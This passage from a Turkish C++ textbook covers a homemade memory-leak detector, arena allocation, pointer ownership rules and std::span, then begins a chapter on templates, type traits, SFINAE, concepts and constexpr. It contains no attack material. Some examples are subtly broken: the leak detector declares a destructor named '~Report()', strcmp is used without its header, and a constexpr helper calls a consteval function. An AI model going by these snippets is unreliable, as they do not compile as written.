        ArenaAllocator stackArena(stackBuffer, sizeof(stackBuffer));
        
        int maxEntities = sizeof(stackBuffer) / sizeof(GameEntity);
        
        auto start = std::chrono::steady_clock::now();
        
        for (int i = 0; i < maxEntities; i++) {
            stackArena.New<GameEntity>();
        }
        stackArena.Reset();
        
        auto elapsed = std::chrono::duration_cast<std::chrono::microseconds>(
            std::chrono::steady_clock::now() - start
        ).count();
        
        std::cout << "Stack Arena : " << elapsed << " us (" << maxEntities 
                  << " entity, " 
                  << (maxEntities * 1000000LL / std::max(1LL, elapsed))
                  << " alloc/sec)" << std::endl;
    }
    
    return 0;
}
```

---

## 19.7 — 🏭 Proje: Bellek Sızıntısı Tespit Aracı

`new`/`delete` çağrılarını takip ederek sızıntıları raporlayan basit ama etkili bir araç. Production'da AddressSanitizer (ASan) kullanılır, ama prensibi anlamak için kendi versiyonumuzu yazıyoruz:

```cpp
// leak_detector.hpp
// #include edin, program sonunda LeakReport() çağırın.
// Her new/delete çağrısında dosya:satır bilgisi kaydedilir.
//
// Kullanım: #define ENABLE_LEAK_DETECTION main.cpp'den önce
//           Program sonunda otomatik rapor üretilir

#pragma once
#include <iostream>
#include <map>
#include <mutex>
#include <string>
#include <cstdlib>

#ifdef ENABLE_LEAK_DETECTION

struct AllocationInfo {
    size_t size;
    const char* file;
    int line;
};

class LeakDetector {
private:
    std::map<void*, AllocationInfo> allocations_;
    std::mutex mutex_;
    size_t totalAllocated_ = 0;
    size_t totalFreed_ = 0;
    size_t peakUsage_ = 0;
    size_t currentUsage_ = 0;
    int allocCount_ = 0;
    int freeCount_ = 0;
    
public:
    static LeakDetector& Instance() {
        static LeakDetector instance;
        return instance;
    }
    
    void RecordAlloc(void* ptr, size_t size, const char* file, int line) {
        std::lock_guard<std::mutex> lock(mutex_);
        allocations_[ptr] = {size, file, line};
        totalAllocated_ += size;
        currentUsage_ += size;
        if (currentUsage_ > peakUsage_) peakUsage_ = currentUsage_;
        allocCount_++;
    }
    
    void RecordFree(void* ptr) {
        std::lock_guard<std::mutex> lock(mutex_);
        auto it = allocations_.find(ptr);
        if (it != allocations_.end()) {
            totalFreed_ += it->second.size;
            currentUsage_ -= it->second.size;
            freeCount_++;
            allocations_.erase(it);
        }
    }
    
    void Report() {
        std::lock_guard<std::mutex> lock(mutex_);
        std::cout << "\n╔══════════════════════════════════════╗" << std::endl;
        std::cout << "║    BELLEK SIZINTI RAPORU              ║" << std::endl;
        std::cout << "╠══════════════════════════════════════╣" << std::endl;
        std::cout << "║ Toplam allocation : " << allocCount_ << std::endl;
        std::cout << "║ Toplam free       : " << freeCount_ << std::endl;
        std::cout << "║ Toplam ayirilan   : " << totalAllocated_ << " byte" << std::endl;
        std::cout << "║ Toplam serbest    : " << totalFreed_ << " byte" << std::endl;
        std::cout << "║ Tepe kullanim     : " << peakUsage_ << " byte" << std::endl;
        
        if (allocations_.empty()) {
            std::cout << "║                                      ║" << std::endl;
            std::cout << "║ ✓ SIZINTI YOK! Tum bellek serbest.   ║" << std::endl;
        } else {
            std::cout << "║                                      ║" << std::endl;
            std::cout << "║ ✗ " << allocations_.size() 
                      << " SIZINTI TESPIT EDILDI:            ║" << std::endl;
            std::cout << "╠══════════════════════════════════════╣" << std::endl;
            
            size_t leakedTotal = 0;
            for (auto& [ptr, info] : allocations_) {
                std::cout << "║ " << info.size << " byte @ " 
                          << info.file << ":" << info.line << std::endl;
                leakedTotal += info.size;
            }
            std::cout << "║ Toplam sizen: " << leakedTotal << " byte" << std::endl;
        }
        std::cout << "╚══════════════════════════════════════╝" << std::endl;
    }
    
    ~Report() { Report(); } // Program çıkışında otomatik rapor
};

// operator new/delete override
void* operator new(size_t size, const char* file, int line) {
    void* ptr = std::malloc(size);
    LeakDetector::Instance().RecordAlloc(ptr, size, file, line);
    return ptr;
}

void operator delete(void* ptr) noexcept {
    LeakDetector::Instance().RecordFree(ptr);
    std::free(ptr);
}

void operator delete(void* ptr, size_t) noexcept {
    LeakDetector::Instance().RecordFree(ptr);
    std::free(ptr);
}

// Makro: new çağrılarını dosya:satır ile değiştir
#define new new(__FILE__, __LINE__)

#endif // ENABLE_LEAK_DETECTION
```

```cpp
// leak_demo.cpp — Sızıntı tespit demo
// Derleme: cl /EHsc /W4 /std:c++17 /DENABLE_LEAK_DETECTION leak_demo.cpp

#define ENABLE_LEAK_DETECTION
#include "leak_detector.hpp"

struct Player {
    int id;
    float x, y;
    Player(int i) : id(i), x(0), y(0) {}
};

int main() {
    std::cout << "=== Leak Detector Demo ===" << std::endl;
    
    // Düzgün kullanım — sızıntı yok
    int* a = new int(42);
    delete a;
    
    Player* p1 = new Player(1);
    delete p1;
    
    // KASITLI SIZINTI — raporda görünecek
    int* leaked1 = new int(100);       // ← sızıntı!
    char* leaked2 = new char[256];     // ← sızıntı!
    Player* leaked3 = new Player(999); // ← sızıntı!
    
    // leaked1/2/3 delete edilmedi → raporda çıkacak
    
    // Program sonunda LeakDetector destructor'ı otomatik rapor üretecek
    return 0;
}
```

## 19.8 — Pointer Discipline: Owning vs Non-Owning

### 🔬 Teknik Derinlik

Modern C++'ta raw pointer **hâlâ** kullanılır — ama kurallar vardır:

```cpp
// ═══ OWNING POINTER: Kaynağın SAHİBİ ═══
// Sahip olan pointer, kaynağı serbest bırakmaktan SORUMLUDUR.
// Her zaman smart pointer kullan:

auto data = std::make_unique<Buffer>(4096);   // unique_ptr = tek sahip
auto shared = std::make_shared<Config>();      // shared_ptr = paylaşımlı sahiplik
WinHandle file(CreateFileA(...));              // Custom RAII wrapper

// ═══ NON-OWNING POINTER: Kaynağa BAKIYOR ═══
// Sahiplik almaz, sadece gözlemler. Raw pointer veya referans uygundur:

void ProcessBuffer(const Buffer* buf) {  // buf'a sahip DEĞİLİZ
    // buf'u silMEYECEĞİZ — çağıran hâlâ sahip
    if (buf) buf->DoWork();
}

void ProcessRef(const Buffer& buf) {     // referans — null olamaz, daha güvenli
    buf.DoWork();
}

// ═══ KURALLAR ═══
// 1. Raw pointer = non-owning observer. Silme sorumluluğu YOK.
// 2. Sahiplik aktarımı → std::unique_ptr (move ile)
// 3. Paylaşımlı sahiplik → std::shared_ptr
// 4. "Belki null" → raw pointer veya std::optional<T&> (C++23)
// 5. "Asla null değil" → referans (T&)
// 6. Contiguous memory view → std::span<T> (C++20)
```

### std::span — Güvenli Dizi Görünümü (C++20)

```cpp
#include <span>
#include <vector>
#include <array>
#include <iostream>

// span: boyut bilgisi taşıyan, non-owning contiguous view
// Raw pointer + size çiftinin güvenli alternatifi

void PrintBytes(std::span<const uint8_t> data) {
    // data.size() her zaman doğru — buffer overflow imkansız
    for (auto byte : data) {
        std::cout << std::hex << (int)byte << " ";
    }
    std::cout << std::endl;
}

void SpanDemo() {
    // C dizisi → span (otomatik boyut çıkarımı)
    uint8_t cArray[] = {0xDE, 0xAD, 0xBE, 0xEF};
    PrintBytes(cArray);                // span<const uint8_t, 4>
    
    // vector → span
    std::vector<uint8_t> vec = {1, 2, 3, 4, 5};
    PrintBytes(vec);                   // span<const uint8_t>
    
    // Alt bölge (subspan) — güvenli
    PrintBytes(std::span(vec).subspan(1, 3));  // {2, 3, 4}
    
    // API tasarımında:
    // KÖTÜ:  void Process(uint8_t* data, size_t len);  // boyut uyuşmazlığı riski
    // İYİ:   void Process(std::span<const uint8_t> data);  // boyut garanti
}
```

### "Her Raw `new` Bir Tasarım Hatasıdır" — İstisnalar

```cpp
// İstisna 1: Placement new (custom allocator, arena)
void* mem = arena.Allocate(sizeof(MyObject));
auto* obj = new (mem) MyObject();  // placement new — arena yönetiyor

// İstisna 2: C API interop (Windows API genellikle raw pointer ister)
auto buffer = std::make_unique<char[]>(MAX_PATH);
GetModuleFileNameA(nullptr, buffer.get(), MAX_PATH);  // .get() ile raw pointer ver

// İstisna 3: Performance-critical sıcak yol (profil sonrası karar)
// Önce smart pointer ile yaz, profil et, darboğaz ise raw'a geç
```

> [!IMPORTANT] **Kural: RAII wrapper'ın içinde HANGİ OS çağrısı yapıldığı her zaman belirtilmelidir.**
> Soyutlama = gizleme DEĞİL. Okuyucu/kullanıcı `~WinHandle()` destructor'ının `CloseHandle()` çağırdığını bilmeli. Yorum veya documentation zorunludur.

---

## 19.9 — Bölüm Özeti

| Proje / Kavram | Teknik | Önem |
|----------------|--------|------|
| RAII prensibi | Destructor'da kaynak bırakma, exception safety | ★★★★★ Temel |
| unique_ptr iç yapısı | Move semantics, zero-overhead, kopyalama yasağı | ★★★★ Bütünlük |
| `win_raii.hpp` | 6 farklı Windows kaynağı için RAII wrapper | ★★★★★ Her projede kullanılacak |
| shared_ptr / weak_ptr | Control block, reference counting, circular reference | ★★★★ Tasarım |
| `arena_allocator.hpp` | O(1) allocation, toplu reset, stack buffer, placement new | ★★★★★ Performans |
| `leak_detector.hpp` | operator new override, dosya:satır takibi, otomatik rapor | ★★★ Debug |
| **Pointer Discipline** | **Owning vs non-owning, std::span, raw pointer kuralları** | **★★★★★ Kalite** |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Pool Allocator" (Orta)

Arena'dan farklı olarak **sabit boyutlu** nesneler için pool allocator yaz:
- Free-list tabanlı: serbest bırakılan bloklar linked list'te tutulur
- `Allocate()` ve `Deallocate()` ikisi de O(1)
- Fragmantasyon yok (tüm bloklar aynı boyut)
- Benchmark: `new`/`delete` ile karşılaştır

### Ödev 2: "COM Smart Pointer" (İleri)

Windows COM nesneleri için RAII wrapper:
- `CoInitializeEx` / `CoUninitialize` çifti RAII ile sarmalanmalı
- `IUnknown::AddRef()` / `Release()` shared\_ptr mantığıyla yönetilmeli
- `CoCreateInstance` wrapper fonksiyonu yazılmalı
- `IShellLink` ile masaüstüne kısayol oluşturan demo

### Ödev 3: "std::pmr Arena Integration" (İleri)

Arena allocator'ı `std::pmr::memory_resource` arayüzüne uyarla:
- `do_allocate()`, `do_deallocate()`, `do_is_equal()` override et
- `std::pmr::vector<int>` ve `std::pmr::string` ile kullan
- STL container'larının arena'dan allocation yaptığını doğrula

---

*Sonraki Bölüm: **Bölüm 20 — Template Metaprogramming ve Compile-Time Hesaplama: SFINAE, Concepts, constexpr ve Type Traits***


# BÖLÜM 20: Template Metaprogramming ve Compile-Time Hesaplama

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"C++ template'leri bir makro sistemi değildir. Derleyicinin içinde çalışan Turing-complete bir programlama dilidir. Çalışma zamanında sıfır maliyet ile derleme zamanında karar veren kod yazabilirsiniz."*

---

## 20.0 — Bu Bölümde Ne Öğreneceksin?

- Fonksiyon ve sınıf template'lerinin mekanizmasını (instantiation, specialization)
- **SFINAE** (Substitution Failure Is Not An Error) ile compile-time karar vermeyi
- C++20 **Concepts** ile template kısıtlamalarını temiz ve okunabilir yazmayı
- `constexpr` ve `consteval` ile derleme zamanında hesaplama yapmayı
- **Type Traits** kütüphanesini ve kendi trait'lerini yazmayı
- **Variadic templates** ile sınırsız parametre alan fonksiyonlar yazmayı
- **CRTP** (Curiously Recurring Template Pattern) ile statik polimorfizm uygulamayı
- Her kavramdan sonra **çalıştırılabilir mini örnek** ve bölüm sonunda **tüm konuları birleştiren kapsamlı proje**

---

## 20.1 — Template Temelleri ve İki Fazlı Derleme

### 🏘️ Köylü Mantığı

Bir pastane düşünün. Kalıplarınız var: yuvarlak, kare, yıldız. Kalıbın kendisi pasta değildir — hamuru dökünce pasta olur. Template = kalıp. `int`, `double`, `std::string` = hamur. `Max<int>` dediğinizde yuvarlak kalıba çikolatalı hamur dökmüş olursunuz. Derleyici her farklı hamur için yeni bir pasta (fonksiyon) üretir.

### 🔬 İki Fazlı Derleme (Two-Phase Lookup)

```
Faz 1 — Template tanımlandığında (instantiation öncesi):
  → Söz dizimi (syntax) kontrolü
  → Template parametresine BAĞIMLI OLMAYAN isimlerin çözümlenmesi

Faz 2 — Template kullanıldığında (instantiation sırasında):
  → Template parametresine BAĞIMLI isimlerin çözümlenmesi
  → Tam tip kontrolü
  → Kod üretimi
```

### 📌 Mini Örnek: Temel Template Mekanizması

```cpp
// mini_template_basics.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_template_basics.cpp
//
// Template'in nasıl instantiate edildiğini ve her tip için
// ayrı kod üretildiğini gösteren minimal örnek.

#include <iostream>
#include <string>
#include <typeinfo>

// ── Fonksiyon template ──
// T henüz bilinmiyor — derleyici bu kodu KULLANILANA KADAR derlemez
template<typename T>
T Max(T a, T b) {
    std::cout << "  Max<" << typeid(T).name() << "> cagrildi" << std::endl;
    return (a > b) ? a : b;
}

// ── Explicit specialization: const char* için özel davranış ──
// String karşılaştırmasında > operatörü pointer adresi karşılaştırır,
// içeriği karşılaştırmaz! Bu yüzden özel versiyon gerekir.
template<>
const char* Max<const char*>(const char* a, const char* b) {
    std::cout << "  Max<const char*> OZEL VERSIYON" << std::endl;
    return (strcmp(a, b) > 0) ? a : b;
}

// ── Sınıf template ──
template<typename T, size_t N>
struct FixedArray {
    T data[N];
    size_t size() const { return N; }
    T& operator[](size_t i) { return data[i]; }
    const T& operator[](size_t i) const { return data[i]; }
    
    void Print() const {
        std::cout << "  FixedArray<" << typeid(T).name() << ", " << N << ">: [";
        for (size_t i = 0; i < N; i++) {
            if (i > 0) std::cout << ", ";
            std::cout << data[i];
        }
        std::cout << "]" << std::endl;
    }
};

int main() {
    std::cout << "=== Template Basics ===" << std::endl;
    
    // Her çağrı FARKLI bir fonksiyon üretir:
    std::cout << "\n-- Fonksiyon Template --" << std::endl;
    int a = Max(10, 20);            // Max<int> instantiate edilir
    double b = Max(3.14, 2.71);     // Max<double> instantiate edilir
    auto c = Max("beta", "alpha");  // Max<const char*> specialization
    
    std::cout << "  Sonuclar: " << a << ", " << b << ", " << c << std::endl;
    
    // Sınıf template — farklı boyut ve tiplerle
    std::cout << "\n-- Sinif Template --" << std::endl;
    FixedArray<int, 5> intArr = {1, 2, 3, 4, 5};
    FixedArray<double, 3> dblArr = {1.1, 2.2, 3.3};
    FixedArray<char, 4> chrArr = {'A', 'B', 'C', 'D'};
    
    intArr.Print();  // Her biri farklı sınıf — sizeof da farklı
    dblArr.Print();
    chrArr.Print();
    
    std::cout << "\n  sizeof(intArr) = " << sizeof(intArr) 
              << " byte (" << intArr.size() << " int)" << std::endl;
    std::cout << "  sizeof(dblArr) = " << sizeof(dblArr) 
              << " byte (" << dblArr.size() << " double)" << std::endl;
    
    return 0;
}
```

---

## 20.2 — Type Traits: Tiplere Derleme Zamanında Soru Sor

### 🔬 Teknik Açıklama

Type traits, bir tipe derleme zamanında soru soran meta-fonksiyonlardır. "Bu tip integral mi?", "Bu tip pointer mı?", "Bu tipin kopyalama constructor'ı var mı?" gibi soruları **çalışma zamanında hiçbir maliyet olmadan** cevaplayabilirsiniz.

### 📌 Mini Örnek: Standart ve Özel Type Traits

```cpp
// mini_type_traits.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_type_traits.cpp

#include <iostream>
#include <type_traits>
#include <vector>
#include <string>

// ══════════════════════════════════════
// Kendi type trait'imizi yazalım
// ══════════════════════════════════════

// "Bu tip bir Windows HANDLE mi?" sorusunu cevaplayan trait
template<typename T>
struct is_windows_handle : std::false_type {};

// void* ve HANDLE (= void*) için true
template<>
struct is_windows_handle<void*> : std::true_type {};

// Kısayol (C++17 variable template):
template<typename T>
inline constexpr bool is_windows_handle_v = is_windows_handle<T>::value;

// "Bu tip serialize edilebilir mi?" — POD benzeri kontrol
template<typename T>
struct is_serializable {
    static constexpr bool value = 
        std::is_trivially_copyable_v<T> && 
        !std::is_pointer_v<T>;
};

template<typename T>
inline constexpr bool is_serializable_v = is_serializable<T>::value;

// ══════════════════════════════════════
// Type trait'lere göre farklı davranış
// ══════════════════════════════════════

template<typename T>
void Serialize(const T& value) {
    if constexpr (is_serializable_v<T>) {
        // Derleme zamanında karar: trivially copyable → memcpy ile yaz
        std::cout << "  [BINARY] " << sizeof(T) << " byte memcpy ile yazildi" 
                  << std::endl;
    } else {
        // Karmaşık tip → string'e çevirme gerekir
        std::cout << "  [TEXT] Karmasik tip, ozel serializer gerekli" << std::endl;
    }
}

// Tip bilgisi yazdıran yardımcı
template<typename T>
void PrintTypeInfo(const char* name) {
    std::cout << "  " << name << ":" << std::endl;
    std::cout << "    integral      : " << std::is_integral_v<T> << std::endl;
    std::cout << "    floating      : " << std::is_floating_point_v<T> << std::endl;
    std::cout << "    pointer       : " << std::is_pointer_v<T> << std::endl;
    std::cout << "    trivial_copy  : " << std::is_trivially_copyable_v<T> << std::endl;
    std::cout << "    serializable  : " << is_serializable_v<T> << std::endl;
    std::cout << "    sizeof        : " << sizeof(T) << std::endl;
}

struct GamePacket {
    int playerId;
    float x, y, z;
    int health;
};

int main() {
    std::cout << "=== Type Traits Demo ===" << std::endl;
    
    std::cout << "\n-- Tip Bilgileri --" << std::endl;
    PrintTypeInfo<int>("int");
    PrintTypeInfo<double>("double");
    PrintTypeInfo<std::string>("string");
    PrintTypeInfo<GamePacket>("GamePacket");
    PrintTypeInfo<int*>("int*");
    
    std::cout << "\n-- Serialize Karari (derleme zamaninda) --" << std::endl;
    GamePacket pkt{1, 10.f, 20.f, 30.f, 100};
    int score = 42;
    std::string name = "Player1";
    std::vector<int> inventory = {1, 2, 3};
    
    std::cout << "  GamePacket: "; Serialize(pkt);   // BINARY
    std::cout << "  int:        "; Serialize(score);  // BINARY
    std::cout << "  string:     "; Serialize(name);   // TEXT
    std::cout << "  vector:     "; Serialize(inventory); // TEXT
    
    return 0;
}
```

---

## 20.3 — SFINAE: Derleme Zamanında Aşırı Yükleme Seçimi

### 🏘️ Köylü Mantığı

Bir restorana gidip "tavuk pirzola istiyorum" diyorsun. Garson menüye bakıyor — tavuk pirzola yok. Ama seni kovmuyor! "Belki normal pirzola istersiniz?" diyor. SFINAE budur: bir template "uygun değilse", hata vermek yerine **sessizce kenara çekilir** ve başka bir aday aranır.

### 📌 Mini Örnek: SFINAE ile Akıllı Fonksiyon Seçimi

```cpp
// mini_sfinae.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_sfinae.cpp
//
// enable_if ile: tipin özelliğine göre FARKLI fonksiyon çağrılır.
// Hatalı tip verildiğinde derleme hatası yerine doğru overload seçilir.

#include <iostream>
#include <type_traits>
#include <string>
#include <vector>

// ══════════════════════════════════════
// 1. enable_if ile SFINAE
// ══════════════════════════════════════

// Sadece integral tipler için çalışır (int, long, char, bool...)
template<typename T>
std::enable_if_t<std::is_integral_v<T>, void>
Process(T value) {
    std::cout << "  [INTEGRAL] " << value 
              << " → bit sayisi: " << sizeof(T) * 8 << std::endl;
}

// Sadece floating-point tipler için çalışır (float, double)
template<typename T>
std::enable_if_t<std::is_floating_point_v<T>, void>
Process(T value) {
    std::cout << "  [FLOAT] " << value 
              << " → hassasiyet: " << sizeof(T) * 8 << " bit" << std::endl;
}

// Sadece pointer tipler için çalışır
template<typename T>
std::enable_if_t<std::is_pointer_v<T>, void>
Process(T ptr) {
    std::cout << "  [POINTER] adres: 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(ptr) << std::dec << std::endl;
}

// ══════════════════════════════════════
// 2. void_t ile "bu tipin X metodu var mı?" tespiti
// ══════════════════════════════════════

// Genel durum: size() metodu YOK
template<typename T, typename = void>
struct has_size_method : std::false_type {};

// Özel durum: T'nin size() metodu varsa bu specialization seçilir
// std::void_t<...>: içindeki ifade geçerliyse void olur,
// geçersizse SFINAE ile bu specialization elenır.
template<typename T>
struct has_size_method<T, std::void_t<decltype(std::declval<T>().size())>> 
    : std::true_type {};

template<typename T>
void PrintInfo(const T& obj) {
    std::cout << "  " << typeid(T).name();
    if constexpr (has_size_method<T>::value) {
        std::cout << " → size() = " << obj.size();
    } else {
        std::cout << " → size() METODU YOK";
    }
    std::cout << std::endl;
}

int main() {
    std::cout << "=== SFINAE Demo ===" << std::endl;
    
    std::cout << "\n-- enable_if ile Fonksiyon Secimi --" << std::endl;
    Process(42);        // INTEGRAL seçilir
    Process(3.14);      // FLOAT seçilir
    Process(100L);      // INTEGRAL seçilir (long)
    int x = 5;
    Process(&x);        // POINTER seçilir
    
    // Process(std::string("test")); // ← DERLEME HATASI: hiçbir overload uymaz
    
    std::cout << "\n-- void_t ile Metod Tespiti --" << std::endl;
    PrintInfo(std::vector<int>{1, 2, 3});  // size() VAR
    PrintInfo(std::string("hello"));        // size() VAR
    PrintInfo(42);                          // size() YOK
    PrintInfo(3.14);                        // size() YOK
    
    return 0;
}
```

---

## 20.4 — C++20 Concepts: SFINAE'nin Okunabilir Hali

### 🔬 Neden Concepts?

SFINAE güçlüdür ama `enable_if_t<is_integral_v<T>>` gibi ifadeler okunması zor, hata mesajları korkunçtur. C++20 Concepts bunun yerine temiz, İngilizce gibi okunan kısıtlamalar sunar.

### 📌 Mini Örnek: Concept Tanımlama ve Kullanma

```cpp
// mini_concepts.cpp
// Derleme: cl /EHsc /W4 /std:c++20 mini_concepts.cpp

#include <iostream>
#include <concepts>
#include <string>
#include <vector>
#include <cmath>

// ══════════════════════════════════════
// 1. Yerleşik (built-in) Concepts
// ══════════════════════════════════════
// std::integral, std::floating_point, std::same_as,
// std::convertible_to, std::copyable, std::movable...

// Sadece tam sayılar kabul edilir
template<std::integral T>
T Factorial(T n) {
    T result = 1;
    for (T i = 2; i <= n; i++) result *= i;
    return result;
}

// ══════════════════════════════════════
// 2. Kendi Concept'lerimizi yazalım
// ══════════════════════════════════════

// "Bu tip sayısal mı?" (integral VEYA floating-point)
template<typename T>
concept Numeric = std::integral<T> || std::floating_point<T>;

// "Bu tipin begin/end metodu var mı?" (iterable mi?)
template<typename T>
concept Iterable = requires(T t) {
    { t.begin() } -> std::input_or_output_iterator;
    { t.end() }   -> std::input_or_output_iterator;
    { t.size() }  -> std::convertible_to<size_t>;
};

// "Bu tip serialize edilebilir mi?" — compound concept
template<typename T>
concept Serializable = std::is_trivially_copyable_v<T> && !std::is_pointer_v<T>;

// "Bu tip, + operatörünü destekliyor mu?"
template<typename T>
concept Addable = requires(T a, T b) {
    { a + b } -> std::same_as<T>;
};

// ══════════════════════════════════════
// 3. Concept'leri fonksiyonlarda kullan
// ══════════════════════════════════════

// Yol 1: template parametresinde
template<Numeric T>
T Square(T x) { return x * x; }

// Yol 2: requires clause
template<typename T>
    requires Iterable<T>
void PrintContainer(const T& container) {
    std::cout << "  [" << container.size() << " eleman]: ";
    for (const auto& item : container) {
        std::cout << item << " ";
    }
    std::cout << std::endl;
}

// Yol 3: trailing requires
template<typename T>
T Add(T a, T b) requires Addable<T> {
    return a + b;
}

// Concept'e göre farklı implementasyon (overload)
void Store(Serializable auto const& data) {
    std::cout << "  [FAST] memcpy ile " << sizeof(data) << " byte yazildi" << std::endl;
}

void Store(auto const& data) {
    std::cout << "  [SLOW] Ozel serializer gerekli" << std::endl;
}

int main() {
    std::cout << "=== C++20 Concepts Demo ===" << std::endl;
    
    std::cout << "\n-- Numeric Concept --" << std::endl;
    std::cout << "  Square(5)   = " << Square(5) << std::endl;
    std::cout << "  Square(3.5) = " << Square(3.5) << std::endl;
    // Square("hello"); // ← DERLEME HATASI: 
    // "the concept 'Numeric' is not satisfied" — ÇOK TEMİZ MESAJ!
    
    std::cout << "\n-- Iterable Concept --" << std::endl;
    PrintContainer(std::vector<int>{10, 20, 30, 40});
    PrintContainer(std::string("ABCDEF"));
    
    std::cout << "\n-- Factorial (integral only) --" << std::endl;
    std::cout << "  10! = " << Factorial(10) << std::endl;
    std::cout << "  7!  = " << Factorial(7) << std::endl;
    // Factorial(3.14); // HATA: floating_point, integral concept'ini sağlamaz
    
    std::cout << "\n-- Serializable Concept --" << std::endl;
    struct Packet { int id; float x, y; };
    Store(Packet{1, 2.f, 3.f});     // FAST (trivially copyable)
    Store(42);                       // FAST
    Store(std::string("hello"));     // SLOW (complex type)
    
    return 0;
}
```

---

## 20.5 — constexpr ve consteval: Derleme Zamanı Hesaplama

### 🏘️ Köylü Mantığı

Kebapçının menüsünde fiyatlar verilmiş ama KDV eklenmemiş. Her müşteri geldiğinde KDV'li fiyatı hesaplamak yerine, menüyü basarken KDV'yi hesaplayıp yazsalar? Müşteri geldiğinde hesaplama yok, direkt okuyor. `constexpr` budur — hesaplamayı derleme zamanında yap, çalışma zamanında sıfır maliyet.

### 📌 Mini Örnek: constexpr ile Derleme Zamanı Hesaplama

```cpp
// mini_constexpr.cpp
// Derleme: cl /EHsc /W4 /std:c++20 mini_constexpr.cpp
//
// constexpr: hem derleme hem çalışma zamanında çalışabilir
// consteval: SADECE derleme zamanında çalışır (C++20)
// constinit: static değişken derleme zamanında başlatılır (C++20)

#include <iostream>
#include <array>
#include <cmath>
#include <numeric>

// ── constexpr fonksiyon: derleme VEYA çalışma zamanında ──
constexpr int Fibonacci(int n) {
    if (n <= 1) return n;
    int a = 0, b = 1;
    for (int i = 2; i <= n; i++) {
        int temp = a + b;
        a = b;
        b = temp;
    }
    return b;
}

// ── consteval: SADECE derleme zamanında çağrılabilir ──
consteval int CompileTimeHash(const char* str) {
    int hash = 0;
    while (*str) {
        hash = hash * 31 + *str;
        str++;
    }
    return hash;
}

// ── constexpr sınıf ──
struct Vec3 {
    float x, y, z;
    
    constexpr Vec3(float x, float y, float z) : x(x), y(y), z(z) {}
    
    constexpr Vec3 operator+(const Vec3& other) const {
        return Vec3(x + other.x, y + other.y, z + other.z);
    }
    
    constexpr float Dot(const Vec3& other) const {
        return x * other.x + y * other.y + z * other.z;
    }
    
    constexpr float LengthSquared() const {
        return Dot(*this);
    }
};

// ── Derleme zamanında lookup table oluştur ──
constexpr auto MakeFibTable() {
    std::array<int, 20> table{};
    for (int i = 0; i < 20; i++) {
        table[i] = Fibonacci(i);
    }
    return table;
}

// Bu tablo .rodata section'a yerleşir — çalışma zamanında hesaplama YOK
constexpr auto FibTable = MakeFibTable();

// String hash'leri derleme zamanında (switch-case'de string kullanma hilesi)
constexpr int H(const char* s) { return CompileTimeHash(s); }

int main() {
    std::cout << "=== constexpr / consteval Demo ===" << std::endl;
    
    // ── Derleme zamanı hesaplama ──
    constexpr int fib10 = Fibonacci(10);  // Derleme zamanında = 55
    constexpr int fib15 = Fibonacci(15);  // Derleme zamanında = 610
    
    std::cout << "\n-- Fibonacci (derleme zamani) --" << std::endl;
    std::cout << "  Fib(10) = " << fib10 << std::endl;
    std::cout << "  Fib(15) = " << fib15 << std::endl;
    
    // ── Lookup table (derleme zamanında oluşturuldu) ──
    std::cout << "\n-- Fibonacci Tablosu (derleme zamani) --" << std::endl;
    std::cout << "  ";
    for (int i = 0; i < 20; i++) {
        std::cout << FibTable[i] << " ";
    }
    std::cout << std::endl;
    
    // ── consteval hash — string'leri switch'te kullan ──
    std::cout << "\n-- consteval String Hash --" << std::endl;
    constexpr int hashHello = CompileTimeHash("hello");
    constexpr int hashWorld = CompileTimeHash("world");
    std::cout << "  hash('hello') = " << hashHello << std::endl;
    std::cout << "  hash('world') = " << hashWorld << std::endl;
    
    // Switch-case'de string kullanma
    const char* command = "attack";
    int cmdHash = CompileTimeHash(command);
    
    switch (cmdHash) {
        case H("attack"): std::cout << "  Saldiri komutu!" << std::endl; break;
        case H("defend"): std::cout << "  Savunma komutu!" << std::endl; break;
        case H("heal"):   std::cout << "  Iyilestirme!" << std::endl; break;
        default:           std::cout << "  Bilinmeyen komut" << std::endl;
    }
    
    // ── constexpr Vec3 ──
    std::cout << "\n-- constexpr Vec3 (derleme zamani) --" << std::endl;
    constexpr Vec3 a(1, 2, 3);
    constexpr Vec3 b(4, 5, 6);
    constexpr Vec3 c = a + b;
    constexpr float dot = a.Dot(b);
    
    std::cout << "  a + b = (" << c.x << ", " << c.y << ", " << c.z << ")" << std::endl;
    std::cout << "  a . b = " << dot << std::endl;
    
    // ── Çalışma zamanında da kullanılabilir ──
    int n;
    std::cout << "\n  Fibonacci hesapla (n gir): ";
    std::cin >> n;
    std::cout << "  Fib(" << n << ") = " << Fibonacci(n) << std::endl; // Runtime
    
    return 0;
}
```

---

## 20.6 — Variadic Templates: Sınırsız Parametre

### 📌 Mini Örnek: Kendi printf ve Tuple

```cpp
// mini_variadic.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_variadic.cpp

#include <iostream>
#include <string>
#include <sstream>

// ══════════════════════════════════════
// 1. Recursive Variadic: type-safe printf
// ══════════════════════════════════════

// Base case: artık argüman kalmadı
void TypeSafePrint(const char* fmt) {
    while (*fmt) {
        if (*fmt == '{' && *(fmt + 1) == '}') {
            std::cout << "[EKSIK ARG]";
            fmt += 2;
        } else {
            std::cout << *fmt++;
        }
    }
}

// Recursive case: ilk argümanı yaz, geri kalanı tekrar çağır
template<typename T, typename... Rest>
void TypeSafePrint(const char* fmt, const T& first, const Rest&... rest) {
    while (*fmt) {
        if (*fmt == '{' && *(fmt + 1) == '}') {
            std::cout << first;  // İlk argümanı yerine koy
            TypeSafePrint(fmt + 2, rest...); // Geri kalanı işle
            return;
        }
        std::cout << *fmt++;
    }
}

// ══════════════════════════════════════
// 2. Fold Expression (C++17): tek satırda ağaç
// ══════════════════════════════════════

// Toplam: (a + b + c + d + ...)
template<typename... Args>
auto Sum(Args... args) {
    return (args + ...);  // Unary right fold
}

// Minimum: recursive değil, fold ile
template<typename T, typename... Rest>
T Min(T first, Rest... rest) {
    T result = first;
    ((result = (rest < result) ? rest : result), ...); // Comma fold
    return result;
}

// Hepsini aynı anda yazdır
template<typename... Args>
void PrintAll(const Args&... args) {
    ((std::cout << args << " "), ...); // Her elemanı yazdır
    std::cout << std::endl;
}

// ══════════════════════════════════════
// 3. sizeof... ile argüman sayısı
// ══════════════════════════════════════

template<typename... Args>
void CountArgs(Args... args) {
    std::cout << "  Arguman sayisi: " << sizeof...(Args) << std::endl;
}

int main() {
